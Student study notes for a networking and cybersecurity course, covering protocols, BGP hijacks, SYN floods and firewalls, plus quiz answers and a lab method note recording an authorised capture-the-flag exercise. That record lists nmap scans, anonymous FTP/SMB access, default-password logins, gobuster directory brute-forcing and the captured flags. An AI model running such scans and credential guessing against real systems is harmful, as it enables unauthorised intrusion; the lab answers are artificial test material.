## Review

<img width="528" height="356" alt="image" src="https://github.com/user-attachments/assets/1fe9177d-deea-412b-89fe-f37cc12aa9a0" />

* **Internet layer**: Links one computer to another computer through the internet with many hops, being able to connect a computer to the network
* **Link Layer**: connecting things that exist on the same medium: same Wi-Fi channel, physical cable
* **Transport layer**: Has port numbers running on devices, it doesn't know the applications running on your machine, so we need to identify those and connect the applications to the devices and they need to be able to communicate with each other

* What is the issue with using this model when connecting to Mars?
* * Because of the round trip time of a packet, it would take too long

### Link Layer
**Node-to-Node delivery on the same network**
* Protocols:
* * Ehternet
* * Wi-Fi
* * Bluetooth
* * USB
* * NFC
* * RFID..
* Address: MAC (hardware) Address
* * hard coded into the device
* * used to identify your and other devices

* To identify other MAC addresses on a LAN you can broadcast and ask who am I
* For the whole internet this wouldn't work, there are too many addresses on the internet to broadcast and ask, would stall everything


---

## Internet / Network Layer

### What guarantees should a network offer?
* guaranteed delivery
* in order packet delivery
* guaranteed delivery within specified time
* guaranteed bandwidth / data rate
* security: No eavesdropping. No diverion to different hosts. No undetected modifiction.

Which guarantees are offered by the IP protocol?

**NONE OF THE ABOVE**
```
Instead it offers a "best-effort" delivery service.
```

* For the internet layer, you try your best to deliver the packets, but no guarantees!

### Network Layer Functions
**Delivery of packets to devices anywhere in the network**
This requires:
* **Addressing**: Each device is assigned a unique IP address
* **PAcketization**: Divide data into manageable packets
* **Routing**: Direct packets across the network from source to destination

* Reassembly of packets are done on the transport Layer
* Router need to decide what path a packet needs to take
* Routers talk to each other and ask neighbours about the structure to figure out what the network layout is and then figures out where to send the packet

### IP Datagram consists of
<img width="528" height="321" alt="image" src="https://github.com/user-attachments/assets/a882efaa-64da-4c14-8799-05424ca68fe2" />

* For IP these are called datagrams, but are basically a blob of bits
* header has many fields
* **important ones**: source address, Destination address
* version contains: 4 in IPv4
* two interesting fields: 
* * **TTL (Time to live)**, important so you don't stall / hold up and send packets endlessly, every packet can only be forwarded so often (255 is the max needed)
* * **Protocol**: is the protocol followed by the packet, not the one IN the packet
* * * What piece of code is followed by this data, typically a port number that processes the data
* * * determines what the next level protocol is

### IPv4 Addresses
* 32 bits, written as four decimal octets (0-255)
separated by dots: 10 . 137 . 0 . 18.
* High end bits are network identifier, low end bits are the hpst address, the boundary is variable.

|  | octet 1 | octet 2 | octet 3 | octet 4 |
| -------- | ------- | -------- | ------- | -------- |
| dotted | 10 | 137 | 0 | 18 |
| binary | 00001010 | 10001001 | 00000000 | 00010010 |

* consists of 4 octets of 8 bits, (4*8 = 32 bits).

* Why octet?
* * Because a byte wasn't always 8 bits, octet is 8, and stands for "eight".

* In the routing table stored in the router are prefixes and not the actual destination addresses, this would required 4 million addresses which change

### CIDR (Classless inter-Domain Routing)

<img width="523" height="199" alt="image" src="https://github.com/user-attachments/assets/9f888a58-68c6-438a-b44a-92a808da5273" />

* An address often comes with a subnetmask

* 10 . 137 . 0 . 18/28: 28 network + 4 host bits
* * IDEA: WE route between networks not IP addresses

* 4 host bits => 2^4 = 16 addresses = 14 hosts + network + broadcast (/31 uses both its addresses, /32 is just one host)
* * There are 16 addresses within the network
* * all host bits set to 0 then you get the address of the network itself
* * * Is technically never given to the host
* * * typically declared as the reserved address
* * all host bits set to 1 is the broadcast address
* * **Special case** /31 uses both addresses, /32 means there is no host bit left, all the address is the network, means that this is an IP address of a host **ALL BITS MATTER**

* .18 is _not_ in 10 . 137 . 0 . 0/28: it sits in 10 . 137 . 0 . 16/28

* The network mask separates the two (network/host), also written as a bit mask
* * Why is this good? Can use a bitwise AND to get the network address only

* **Be careful** with the bits, the boundary of the network lies in the bits of 28
* Figuring out the boundary is easier in binary

### IPv4 Reserved Addresses
* Localhost: 127.0.0.1 (actually the entire 127/8 range)
* local private networks: 10/8, 172.16/12, 192.168/16, ..
* Multicast: 224. - 239. (Most-significant bit pattern of 1110)
* Limited (local) broadcast: 255.255.255.255/32
* Complete list: [Wiki IP addresses](https:
//en.wikipedia.org/wiki/Reserved_IP_addresse)

* Every computer on the planet is 127.0.0.1
* * it's a virtual network interface used to connect to your own computer without reaching the network
* * technically 127/8 is the range

* anything starting with a 10, 172.16 and 192.168, these are local private networks, they are **not** routed on the internet
* * several local networks can use the same private network addresses

* mulicast: addresses that can reach multiple hosts

* all btis set to 1: there is a broadcast address, only used locally if you don't know anything about the network (like just starting your computer) 
* * your computer gets its IP address from the DHCP server

### NAT: One Public Address, Many Hosts
<img width="529" height="321" alt="image" src="https://github.com/user-attachments/assets/e8ad4694-3c58-47a2-82a3-d99fe0e886b9" />

* A router has two interfaces, one to the inside of the network and one to the outside (internet)
* * inside is the private network address
* * outside is the valid IP address (unique)

* The host sends a packet with it's private ip address to the router, then the router changes the source with it's own outside IP address
* how does the router know to send to HOST A or HOST B?
* * it keeps a mapping in a NAT Table
* * the 5:50001 is a port number, so it selects an open port
* * The port numbers are different and have 16 bits (55 thousand~) entries, that's all the router can do, otherwise it can't distinguish between

* NAT for example in a university keeping one NAT table is very challenging
* Outside packets can't reach a LAN host if it's sending from the outside, it doesn't know your IP address, you would need to have an entry set up in the NAT table, you can achieve this with NAT forwarding

### NAT: Usability vs. Security Impact
* **What it buys**: many hosts behind one address
(IPv4 conservation), and no unsolicited inbound
connection — there is no table entry to deliver it to.
* **What it costs**: end-to-end connectivity (P2P, VoIP,
self-hosted services), attribution (the world sees the
gateway, not the device), and state (a reboot clears
the table).
* **What opens holes**: UPnP and NAT-PMP let an
application ask the router for a forward, and under
CGNAT you share the address with strangers and
cannot forward at all.
* **It is not a firewall**: it forwards whatever is
solicited, and a phishing click is solicited.

* NAT does not work as a firewall and it does NOT protect you
* * the NAT table isn't a rule decided who gets in

### How is Data Delivered? - Packet Switching
<img width="522" height="284" alt="image" src="https://github.com/user-attachments/assets/4cfd0d37-a65e-4d19-b9dc-42b2c0a75cde" />

* Each data is broken into packets
* each packet is broken individually

### Routing: One Hop at a Time
* A router forwards by looking the destination up in a
**forwarding table** and sending the packet to the
next hop. It never holds the whole path — the next
router repeats the lookup.
* The table is filled by a routing protocol from its
neighbours’ updates (algorithms compute the best
path) or by hand, as a static route. Learning and
forwarding are separate jobs.
* **Longest prefix match** chooses: with 10.0.0.0/8
and 10.1.1.0/24 both in the table, 10.1.1.7 follows
the /24, because it is the more specific claim.

* There is a table (forwarding table)

* Routing does not take the shortest path, it's controlled by politics and policies, some entities pay to have packets routed a certain way

### Internet Routing

<img width="518" height="307" alt="image" src="https://github.com/user-attachments/assets/5c459951-b049-48f0-8b0b-04b83070b66b" />

* The ineternet is a roughly distributed and somewhat hierarchical system
* each network is called an autonomous system (AS)
* each AS connects with a border gateway protocol (BGP)

### BGP: Announcements Nobody Verifies
* Between autonomous systems BGP is a claim — “I
can reach this prefix” — and routers believe it.
* Which promise wins is policy, not efficiency:
peering and transit agreements, price, politics.
* **Nothing proves ownership**. With longest prefix
match, a more specific announcement pulls the
traffic: a **BGP hijack. Fix**: RPKI signs who may
originate a prefix; only partly deployed.
* 2008: Pakistan Telecom announced
208.65.153.0/24, a /24 inside YouTube’s /22, to
block YouTube at home. Its upstream passed it on
unchecked, and YouTube was unreachable
world-wide for about two hours.

* BGP has these politics and policies, like CIA might not want packets routed through IRAN for example
* BGP hijack:
* * send a wrong announcement to a router (which has complete trust from the other side)
* * essentially by doing this you can become a man-in-the-middle receive traffic and send it out (also reading it)
* * **can also be a DDoS**: the 2008 Pakistan Telecom issue:
* * * Pakistan telecom announced a prefix that didn't go anywhere, idea was to advertise this inside Pakistan inside youtube, they made a mistake, the pakets weren't actually only isolated to Pakistan, instead it went upstream and the whole world started forwarding to Pakistan, so youtube globally was down

### Subprefix hijack
<img width="503" height="327" alt="image" src="https://github.com/user-attachments/assets/2d048228-201a-45b7-9ee2-32bda2b013ea" />

* This is an image with the youtube Pakistan incident
* All traffic that was supposed to go to youtube was sent to Pakistan telecom
* As soon as the address is more unique it's preferred
* as they used 208.65.153.0/24 and youtube has 208.65.153.0/22

---

## Transport Layer
```
provides end-to-end connectivity between processes /
programs, identified by port numbers.
```

| TCP    | UDP |
| -------- | ------- |
| Connection-oriented:a three-way handshake (SYN, SYN-ACK, ACK) before any data moves  | Connectionless: no handshake, no statekept, no guarantees.    |
| Delivery guaranteed; flow and congestion control | Nothing to set up, which is why it is fast.     | 
| Carries HTTP, SMTP, SSH    | Carries DNS, streaming, VoIP    |

* **UDP**: doesn't give you anything that IP doesn't have, except port numbers, still no guarantees, send something hope it arrives, nobody will know
* * Why is this useful?
* * * Useful for things that are small, like DNS request (asking what is the domain name?) small packet and you expect an answer anyways
* * * Want as little overhead as possible!
* * * used in streaming, guaranteed delivery is not as important, speed is important, you want packets now, not 5 minutes later

* **TCP**: 
* * Gives guaranteed delivery
* * flow and congestion control, if it sees there is too much traffic the sender slows down and so on
* * delivery in order automatically, get the exact same sequence of bytes
* * in order to work, it needs a three-way handshake SYN, SYN-ACK, ACK
* * * Adds at least round-trip time and thus takes longer
* * SMTP / SSH use for example TCP

### Where the Transport Layer Is Attacked
* **SYN flooding**, TCP
half-open connections, never completed
the state table fills; real clients are refused
Defence: SYN cookies
* **Source spoofing**, UDP
no handshake, so no verification of the sender
small query, large answer, aimed elsewhere
Defence: ingress filtering (BCP 38), no open resolvers
* **The Pattern**: Each attack abuses something the
protocol needs to do its job.

* SYN Flood: send many SYN packet to the server, for every SYN packet it reserves memory, if you send enough of them with spoofed source addresses, so you don't care about the ACK, you just overflow the server.
* * Defend for this is called a SYN cookie

* UDP there is no handshake, no verification of the sender, so the SYN flooding attack wouldn't work there
* * you can spoof the address however to send the source to the wrong address
* * you can send a small query to get a large answer with a spoofed source address, the server will then send the large answer to the victim

---

## Application Layer

### The Web: HTTP (Default port: 80)
* Request and response: a method, a status code
* **Stateless protocol** — cookies carry the state
* URL, headers, cookies, body, all clear text
* Anyone on the path can read it, and rewrite it
* Hidden paths stay accessible even if no link exists

```
GET / account HTTP /1.1
Host: bank. example
Cookie: session =8 f3a2c91d4e7b6a5
```

* That cookie is as good as the password
⇒ use HTTPS (Port 443) = HTTP inside TLS

* it's just a plain text protocol, anyone can reading, the requests sent to answer the protocol can be read and contain secrets, and the cookies are as good as the password, because someone can hijack your sessions if they get hold of your cookies

### TLS (Transport Layer Security):
* Between the application and TCP: it wraps HTTP,
SMTP, IMAP.
* It buys **confidentiality**, **integrity** and
**authentication** (see the Cryptography lecture).
* It hides the **payload**, not the **connection**:
addresses, ports, byte counts and timing stay
visible.
* **Authenticity** /= **honesty**: a valid certificate is not a
safe site.
* * browser checks if the certificate is valid, but not whether the website has good intent and doing something malicious

* if you encrypt the traffic, then the firewall can't actually see the traffic and can't do it's job, so firewalls can't see inside HTTPS streams

```
Security Context: the firewall’s blind spot
A firewall cannot see inside an HTTPS stream, but it
can see where it goes.
```

### TLS Handshake: Setting Up the Key
* **1 The client sends ClientHello**: the versions and
suites it supports, a random value, the server name
(SNI), and its key share.
* **2 The server sends ServerHello**: the suite it chose,
its random value, its **certificate** and chain, and its
key share.
* **3 The secure connection** is established: both sides
hold the same key after one round trip, because
the client’s share was in its first message (older
versions needed two).

### Remote Administration: Telnet vs. SSH
```
Telnet (Port 23) - The Legacy
* Obsolete, but common in old routers and IoT devices.
* Flaw: everything is in cleartext, passwords included
```
* Remote connecting to machines
* No encryption in telnet
* everyone on the same network can read the messages sent
* * which is why it is not typically used
* * much simpler and much cheaper, so they still exist and should only run in a separate network where nobody can read what you are doing

```
SSH (Secure Shell, Port 22)
* The encrypted replacement for Telnet; also the basis of scp and sftp.
* You run it as ssh user@host; authentication is with a key pair, not a password.
```
* Key-pair: better than password, password would be stored on the server

### Hardening SSH
SSH runs on almost every server: guessing passwords
and usernames is the cheapest attack there is.

* **Keys, no passwords**: PasswordAuthentication no —
a key cannot be guessed.
* **No root login**: PermitRootLogin no — log in as
yourself, then escalate deliberately.
* **Only the accounts that need it**: AllowUsers, and
disable the rest.
* **Slow the guessing down**: fail2ban, rate limits, and
a firewall rule for the addresses that administer the
box.
* **Expose less**: bind to a management network or
require a jump host, rather than listening on the
public Internet.

* Don't allow root logins!
* * Roots exist on every system, so it could be used as a username and only need to guess the password
* disable passwords
* slow guessing down, with rate limits

### DNS (Port 53)
```
Names to addresses

ru.is → 76.76.21.21 today: the name is for
people, the address is what routers use.
A resolver answers from its cache or walks from
the root; ask it with dig ru.is.
```
```
Why it is worth attacking

UDP and cleartext by default, no authentication:
whoever answers first is believed.
Cache poisoning, tunnelling, amplification,
typosquatting.
```

* DNS gives you a mapping, maps the domain to an address
* * ask nicely: please give me the IP address for this domain

### DHCP (Ports 67/68)
```
Assigns addresses
Hands a new device its IP address, gateway, DNS
servers and netmask — everything it needs to
join the network.
```
```
No authentication
Rogue DHCP: an attacker races the real server
and answers first, handing the victim its own
gateway — a Man-in-the-Middle from the first
packet.
```

### Email
* **SMTP (sending)**: client → server → server; TLS
(SMTPS, STARTTLS) covers the wire today — but the
sender is not authenticated, so any message may
carry any From: address.
* **IMAP and POP3 (retrieval)**: log in and pull the
mailbox, over TLS in practice; the credential is what
gets stolen.
* * By default this is all in clear text
* * mitigation: you can run this over TLS encrypted channel
* **Defence**: SPF, DKIM and DMARC are DNS records
saying who may send for a domain, checked by the
receiver. The From: header proves nothing on its
own.

* What is not protected: is the from: to: cc: bcc: lines, you can write ANY text in the from: line for example, the server doesn't check, you can write anything you want in there
* * There is _some_ protection with SPF, DKIM and set which senders are allowed in the domain

### File Sharing
* **FTP (ports 20/21)**: nothing is encrypted, and
control (21) and data (20) are separate channels.
Use SFTP or FTPS instead.
* **SMB (port 445)**: NTLM authentication can be
relayed to another server, and SMBv1 gave remote
code execution — EternalBlue, WannaCry,
NotPetya.
* * SMBv2 solved the issue of authentication being relayed to another server
* **Defences**: SFTP instead of FTP; SMBv1 off, signing
required, 445 blocked at the boundary.

* Bottom line: do not use SMBv1 and block 445 at the boundary

### Interacting with the text-based protocols
**SMTP (Raw Interaction)**

<img width="511" height="273" alt="image" src="https://github.com/user-attachments/assets/555bc214-e1ed-4477-a17f-811f451b6177" />

* the MAIL FROM: isn't actually who the mail is from, by doing this you can write your own header fields to impersonate someone, the headers can be written in the subject for example

### SMB
SMB is a binary protocol, but has simple text-based clients similar to FTP.

<img width="504" height="282" alt="image" src="https://github.com/user-attachments/assets/d12c2e26-5e40-4593-8f87-a3e3569c2741" />

---

## Security

### Packet Filtering Firewalls
How it works:
* **Location** the network boundary
* **Logic**: compares packet headers against an **Access Control List** (ACL)
* **Criteria**: source and destination IP and port, protocol connection state
* **Action**: ALLOW OR DROP

**Example ACL RULE SET**
| Src | Port | Dest | Act |
| ---- | ---- | ---- | ---- |
| Any | 443 | web | ALLOW |
| Admin | 22 | web | ALLOW |
| Any | 445 | Any | DENY |
| Any | Any | Any | DENY |
* safer to default DENY then to ALLOW, attackers don't complain if they are denied they just try something else

* **Blind spot** https/443 is allowed for any url — reading the
request is what an application-layer firewall is for.

### Virtual Private Networks (VPN)
* **What it is**: an encrypted tunnel to a gateway
* Past that gateway, you are the gateway
* **Buys**: privacy on the path — hotel Wi-Fi, the ISP
* **Buys**: a different source address
* **Does not buy anonymity**: the operator sees every
destination
* **Does not fix** a compromised laptop
* **“No logs”** is a vendor claim
* Trust moves; it does not disappear

* This does not buy you anonymity, you do send the source address from the VPN, but the provider of the VPN server sees every destination

### Tor
<img width="524" height="199" alt="image" src="https://github.com/user-attachments/assets/c1b4f7a5-ffc7-4fa4-8da5-2de1de86d281" />

* **Buys**: The site sees the exit, not you
* **Does not buy**: Cover from an observer at both ends
* **Does not buy**: cover from yourself - a login ends it

* Using TOR isn't enough, if you login into something personal, the browser knows who you are, it doesn't know where the traffic is coming from, but doesn't really matter if it knows YOU

---

## Tools

### Connectivity & Path (Layer 3)
**ping** & **traceroute**

<img width="524" height="299" alt="image" src="https://github.com/user-attachments/assets/6e1e40e9-8a31-4507-9ae4-eeab32b8d7de" />

### CLI Tools: Interfaces (L2/3)
**ip addr**
**ip route**
**ip neigh**

<img width="533" height="301" alt="image" src="https://github.com/user-attachments/assets/355738e4-c1ab-45a4-af2a-dbd450474e2b" />

### CLI Tools: Sockets & DNS (L4/L7)
**ss**
**dig**: asks about mail servers, what is a mail sent to?
**nslookup**: simpler then dig

<img width="528" height="287" alt="image" src="https://github.com/user-attachments/assets/f7224484-f7f7-483e-9f6e-5574f34fa6e0" />

### CLI Tools: Security & Debugging
**writeshark / tcpdump / tshask**
**nmap**: is typically with the right flags seen as running an attack, can be used to check which addresses answer on the subnet and which ports are open, also useful to see which ssh version is run on the machine, attackers could exploit older versions

<img width="527" height="300" alt="image" src="https://github.com/user-attachments/assets/28f12e6b-f892-4a03-ba32-95d0b1f48887" />

### CLI Tools: Talking to Services
**curl**
**ftp**
**smbclient**
**etlnet / nc**
**mosquitto_sub**

<img width="540" height="317" alt="image" src="https://github.com/user-attachments/assets/cd53c535-86bc-4970-a572-e9fe1eb05598" />


### nmap: Three Different Questions
* nmap -sn 10.137.0.0/28 — **who is there**: no ports,
just which of the fourteen usable addresses answer
* nmap -sV 10.137.0.5 — **which ports are open**: on
one host, the common ports only
* nmap -sV -p- 10.137.0.5 — **every port** and what is
listening on each (-sV)

**Unauthorized scanning can be a criminal offence!**
The lab’s range is yours for the afternoon.
**Anywhere else, ask first and get the answer in
writing!**

---

## Further Studies
* **Trusting the inside**: UPnP asks the NAT router for
a forward and the mapping stays. Why does that
make NAT not a firewall? What breaks when you
switch UPnP off?
* **Inspecting HTTPS**: A corporate firewall reads TLS
end-to-end encrypted traffic. How can it do that? I
what way could this weaken security instead if
increasing it?
* **Poisoned names**: A DNS resolver is lied to, so the
bank’s domain name gets mapped to the attacker’s
IP address. Can they read the session? What
protects you against this attack? What do browsers
do to protect users that don’t understand the
technology? Look up DNSSEC — the fix exists, so
why is it not used everywhere?

---

## Lab 7: The inside Job
* **One way in**: ssh <username>@<jump host> with your
Lab 2 key; the range answers nobody else
* **Scope**: 10.137.0.0/28, scanned from the jump host
— not the jump host, not outside, not each other
* **Method note**, a fifth of the marks: per flag, the
machine, the exact command, the weakness
* **Bonus**: what the network is, and what gave it away

---

## Bottom Line
The exam is more about the vulnerabilities, and that many of the things on the internet are plain text, certificates are important, you can't trust the other side
* less about the networking.

---

# Quiz 7
**1. Your target range is `192.168.50.0/24`. Treating its first and last addresses as the network and broadcast addresses, how many are left for hosts?**
```
To understand this question, there are 24 bits allocated as the network portion, since the first and last addresses are treated as the network and broadcast address, that leaves us with 2^8 = 254 left for the host.
(INCORRECT)
```

**2. Why does ARP poisoning succeed against a switched network?**
```
A host believes an ARP reply it never asked for.
```

**3. Which control keeps an unknown device off a wall socket in the first place?**
```
802.1X: the port authenticates the device.
With a port based authentication, the device connecting needs to authenticate before it can actually connect.
```
**4. A "BadUSB" attack (such as a Rubber Ducky) bypasses firewall restrictions and antivirus checks by identifying itself to the Operating System as which type of device?**
```
A Human Interface Device (Keyboard).
The OS generally trusts keyboards, so to perform the BadUSB you can tell the OS that you are connecting as a keyboard, but could be something else entirely.
```
**5. In a BGP Hijacking attack, how does an attacker convince global routers to send traffic to them instead of the legitimate victim?**
```
By announcing a more specific prefix than the victim holds.
```

**6. Why does a SYN flood exhaust a server rather than merely annoy it?**
```
The server keeps state for every half-open connection.
```

**7. If you are configuring a standard Packet Filtering Firewall, which of the following pieces of information can you use to create a rule? (Select all that apply)**
```
The Transport Protocol (TCP, UDP, or ICMP).

The Source IP Address

The Destination Port Number.
```


**8. An administrator argues that because their network uses Network Address Translation (NAT), it is immune to malware infections. Is that assumption correct?**
```
No, because NAT only rewrites addresses; it inspects nothing
```

**9. A resolver answers `bank.example` with an address the attacker chose. Why is that possible?**
```
DNS answers carry no authentication: whoever answers first is believed.
```

**10. Why is it possible for a malicious actor to send an email that looks like it came from a trusted CEO (ceo@company.com) without needing to hack the CEO's account?**
```
SMTP does not check that the sender may use the domain in `From:`.
```

---

# Lab 7 - Method Note
# Method Note — Lab \7: \Network Scanning

# Lab 7 - Method Note
# Method Note — Lab \7: \Network Scanning

<!--
HOW TO USE THIS TEMPLATE
  - Replace every <angle-bracket> placeholder.
  - Keep it SHORT: this is a record of HOW you did the lab, not a report.
    One line per command is enough. Delete these HTML comments before submitting.
  - Submit this file as  method_note.md  alongside your flags/answer on Canvas.
-->

**Course:** T-401-ICYB — Introduction to Cyber Security
**Lab:** \7 — \Network Scanning
**Seed:** \<your seed>
**Group members:** \olis25, \bjarkii20, \thorbjorg25, \massimiliano26

---

## 1. Summary
<!-- 1–2 sentences: what you set out to do and whether you succeeded. -->
\<e.g. We snapshotted the forest, ran the mutator, and produced the Deleted/Changed/Created lists; the verifier accepted all three.>

## 2. Commands used
<!--
For each meaningful command, give:
  - the command (as you actually ran it),
  - what it does (one line),
  - why you used it here / what it revealed,
  - (if applicable) the vulnerability or weakness it exploits.
Add or remove rows as needed. "Vulnerability" is often N/A for tooling labs
(e.g. Lab 3/4) and IS relevant for exploitation labs (e.g. Lab 5).
-->

| # | Command | What it does | Why / what it revealed | Vulnerability exploited (or N/A) |
|---|---------|--------------|------------------------|----------------------------------|
| 1 | `nmap -sn 10.137.0.0/28` | `Shows which addresses are available` | `To see how many networks there were` | `N/A` |
| 2 | `nmap -sV -p- 10.137.0.X` | `To see the service names, versions and banners` | `Can read which ports and services are available with -t "#" to subscribe to mutli-level wildcard topic` | `N/A` |
| 3 | `mosquitto_sub -h 10.137.0.13 -p 1883 -t "#"` | `Connect to MQTT broker running on host with a specific port` | `To inspect the message payload` | `` |
| 4 | `ftp 10.137.0.12 21` | `connects to an open port with file transfer protocol` | `Saw that a port was open with file transfer` | `no authentication required` |
| 5 | `ftp> get router_config_backup.txt` | `transfer a file from the guest to the host` | `Saw a juicy file name and I wanted to read its inputs (with flag)` | `no password protection or security on router_config_back file` |
| 6 | `curl -u admin:12345 http://10.137.0.11/live/` | `connect to a http server with credentials on a specific ip address` | `with a commonly used password it revealed the flag` | `commonly used password exploited` |
| 7 | `smbclient -L //10.137.0.12 -N` | `Connects to the server with smb with the list flag to see the list` | `To see the list of available files on the server` | `no authentication on the smb connection` |
| 8 | `smb: \private\> get passwords.txt` | `download the smb file over to the host` | `get the passwords file` | `N/A` |
| 9 | `cat passwords.txt` | `read the passwords file from host` | `shows the input of the password.txt` | `N/A` |
| 10 | `gobuster dir -u http://10.137.0.13/api/ -w /usr/share/dirb/wordlists/common.txt -x json` | `uses the common.txt file provided to search for hidden files under a directory with json format` | `Was trying different file formats on /api/` | `Showed a hidden file that shouldn't have been found` |
| 11 | `curl http://10.137.0.13/api/config.json` | `connect via HTTP to a hidden file` | `to see the hidden file content` | `N/A` |
| 12 | `curl -s http://10.137.0.10:8200/rootDesc.xml` | `After using gobuster with .xml connected to a rootDesc.xml via http` | `it revealves the contents of a hidden file` | `N/A` |
| 13 | `telnet 10.137.0.1` | `access the broadcast console with telnet` | `noticed that the broadcast contained a console, wanted to try accessing it with telnet` | `with a common username /password admin:admin got access to the flag` |
| 14 | `gobuster dir -u http://10.137.0.1/ -w /usr/share/dirb/wordlists/common.txt -x cfg` | `utilizes the gobuster on the common.txt file to find file type cfg` | `revealed a hidden file backup.cfg` | `gobuster revealing hidden files` |
| 15 | `curl -i -s http://10.137.0.11/system.ini` | `connect to the hidden file with http` | `to see the content of the hidden file` | `being able to connect without authentication` |
| 16 | `gobuster dir -u http://10.137.0.10/settings/ -w /usr/share/dirb/wordlists/common.txt -x ini,cfg,conf,txt,json,xml,bak,log` | `bruteforce on hidden file types with gobuster` | `revealed a hidden file .conf` | `N/A` |
| 17 | `curl -i -s http://10.137.0.10/settings/system.conf` | `connects to the hidden file with HTTP` | `to view the contents of the hidden file` | `No authentication required`|

## 3. Reproduce it
<!--
A short, ordered list (or a small script) that a TA could follow to reproduce
your result from the downloaded artifact. Keep it copy-pasteable.
-->
```bash
# mosquitto_sub -h 10.137.0.13 -p 1883 -t "#"
# ftp 10.137.0.12 21
# get router_config_backup.txt
# exit
# cat router_config_backup.txt
# curl -u admin:12345 http://10.137.0.11/live/
# smbclient //10.137.0.12/family_docs -N
# cd ./private
# get passwords.txt
# exit
# cat passwords.txt
# curl http://10.137.0.13/api/config.json
# curl -s http://10.137.0.10:8200/rootDesc.xml
# Telnet 10.137.0.1
# username: admin, password: admin
# curl -i -s http://10.137.0.11/system.ini
# curl -i -s http://10.137.0.10/settings/system.conf
```## Results from commands

### nmap -sn 10.137.0.0/28
```Find which addresses are alive on the server```
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-01 12:06 GMT
Nmap scan report for 10.137.0.1 -> ends in 1 = broadcast address
Host is up (0.00023s latency).
Nmap scan report for 10.137.0.10
Host is up (0.00018s latency).
Nmap scan report for 10.137.0.11
Host is up (0.000068s latency).
Nmap scan report for 10.137.0.12
Host is up (0.00012s latency).
Nmap scan report for 10.137.0.13
Host is up (0.00014s latency).
Nmap scan report for icyb-jumphost (10.137.0.14)
Host is up (0.000039s latency).
Nmap done: 16 IP addresses (6 hosts up) scanned in 1.31 seconds

### nmap -sV -p- 10.137.0.10
``` This lists the service names, versions, and banners tells me what each machine is! ```
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-01 12:10 GMT
Nmap scan report for 10.137.0.10
Host is up (0.00019s latency).
Not shown: 65532 closed tcp ports (conn-refused)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp   open  http    nginx
8200/tcp open  upnp    MiniDLNA 1.3.3 (OS: Debian; DLNADOC 1.50; UPnP 1.0)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### nmap -sV -p- 10.137.0.11
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-01 12:17 GMT
Nmap scan report for 10.137.0.11
Host is up (0.00017s latency).
Not shown: 65532 closed tcp ports (conn-refused)
PORT    STATE SERVICE VERSION
22/tcp  open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp  open  http    nginx (reverse proxy)
554/tcp open  rtsp?
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port554-TCP:V=7.94SVN%I=7%D=12/1%Time=6B0EBAE1%P=x86_64-pc-linux-gnu%r(
SF:NULL,5F,"RTSP/1\.0\x20200\x20OK\r\nServer:\x20HydraCam/RTSP\x201\.0\r\n
SF:CSeq:\x201\r\nPublic:\x20OPTIONS,\x20DESCRIBE,\x20SETUP,\x20PLAY\r\n\r\
SF:n");
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.14 seconds


Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.14 second

## nmap -sV -p- 10.137.0.12
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-01 12:18 GMT
Nmap scan report for 10.137.0.12
Host is up (0.00023s latency).
Not shown: 65531 closed tcp ports (conn-refused)
PORT    STATE SERVICE     VERSION
**21/tcp  open  ftp         vsftpd 2.0.8 or later**
22/tcp  open  ssh         OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
139/tcp open  netbios-ssn Samba smbd 4.6.2
445/tcp open  netbios-ssn Samba smbd 4.6.2
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.07 seconds

## nmap -sV -p- 10.137.0.13
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-01 12:20 GMT
Nmap scan report for 10.137.0.13
Host is up (0.00018s latency).
Not shown: 65532 closed tcp ports (conn-refused)
PORT     STATE SERVICE                  VERSION
22/tcp   open  ssh                      OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp   open  http                     nginx
1883/tcp open  mosquitto version 2.0.21
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 15.15 seconds

## mosquitto_sub -h 10.137.0.13 -p 1883 -t "#"
online
**L7FLAG{mqtt_0p3n_br0k3r_sub}**
21.5C
locked
^C

* This connects to an MQTT broker
* * MQTT broker: is a central service that receives messages from sending devices and routes them to the right receiving devices over the MQTT protocol

## ftp 10.137.0.12 21
* username: anonymous

## ftp> ls
229 Entering Extended Passive Mode (|||10710|)
150 Here comes the directory listing.
-rw-rw-r--    1 0        0              56 Sep 19 20:55 README.txt
drwxrwxr-x    2 0        0            4096 Sep 19 20:55 backups

## ftp> get README.txt
ftp> get README.txt
local: README.txt remote: README.txt
229 Entering Extended Passive Mode (|||22445|)
150 Opening BINARY mode data connection for README.txt (56 bytes).
100% |*******************************************|    56      658.88 KiB/s    00:00 ETA
226 Transfer complete.
56 bytes received in 00:00 (205.59 KiB/s

## ftp> get router_config_backup.txt
local: router_config_backup.txt remote: router_config_backup.txt
229 Entering Extended Passive Mode (|||14600|)
150 Opening BINARY mode data connection for router_config_backup.txt (165 bytes).
100% |*******************************************|   165      266.33 KiB/s    00:00 ETA


## curl -u admin:12345 http://10.137.0.11/live/
<!DOCTYPE html>
<html><head><title>HydraCam :: Live</title></head>
<body style="font-family:sans-serif">
<h2>Live Camera Feed - Front Door</h2>
<p>Stream: rtsp://10.137.0.11:554/stream1</p>
<!-- admin console token: L7FLAG{d3fault_c4m_adm1n_12345} -->
</body></html>

## smbclient -L //10.137.0.12 -N

	Sharename       Type      Comment
	---------       ----      -------
	print$          Disk      Printer Drivers
	family_docs     Disk      
